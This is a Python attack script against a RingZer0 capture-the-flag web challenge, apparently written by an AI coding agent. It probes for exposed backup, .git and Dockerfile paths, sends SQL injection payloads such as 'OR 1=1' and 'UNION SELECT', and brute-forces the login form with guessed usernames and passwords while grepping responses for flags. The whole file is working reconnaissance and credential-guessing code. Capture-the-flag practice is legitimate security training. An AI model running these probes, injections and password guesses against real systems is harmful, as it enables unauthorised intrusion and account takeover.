#!/usr/bin/env python3
import html
import re
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10357/"


def clean(s):
    s = re.sub(r"<[^>]+>", " ", s)
    return re.sub(r"\s+", " ", html.unescape(s)).strip()


def fetch(path, data=None):
    headers = {"User-Agent": "codex-farmer2-lowreq/1.0"}
    body = None
    if data is not None:
        body = urllib.parse.urlencode(data).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(urllib.parse.urljoin(BASE, path), data=body, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            text = r.read().decode("utf-8", errors="replace")
            return r.status, dict(r.headers), text
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode("utf-8", errors="replace")


def main():
    paths = [
        "/", "/index.php", "/index.php~", "/index.php.bak", "/index.phps",
        "/.git/HEAD", "/robots.txt", "/composer.json", "/Dockerfile",
        "/js/bootstrap.bundle.min.js", "/css/bootstrap.min.css",
        "/image/848bedc8841241cf5f6ba94dd97c9e20/cow.png",
        "/?debug=1", "/?source=1", "/?show_source=1", "/?id=1%27",
        "/?id=1%20OR%201=1", "/?id=-1%20UNION%20SELECT%201,2,3,4",
    ]
    for path in paths:
        status, headers, text = fetch(path)
        print(f"\n=== GET {path} status={status} type={headers.get('Content-Type')} len={len(text)}")
        print(clean(text)[:1200])

    guesses = []
    # Try simple name-derived credentials for visible users and admin.
    for login in ["Administrator", "admin", "Bo", "Chandler", "bo", "chandler", "bchandler", "bo.chandler", "The Singing Artichoke"]:
        for pw in ["password", "Password", "admin", "Administrator", "bo", "chandler", "Bo", "Chandler", "bchandler", "farmer", "Farmer"]:
            guesses.append((login, pw))
    for login, pw in guesses:
        status, headers, text = fetch("/", {"login": "login", "user##login": login, "user##password": pw})
        c = clean(text)
        flags = re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", c)
        if "Invalid credentials" not in c or flags:
            print(f"\n=== LOGIN HIT login={login!r} pw={pw!r} status={status} flags={flags}")
            print(c[:1600])


if __name__ == "__main__":
    main()
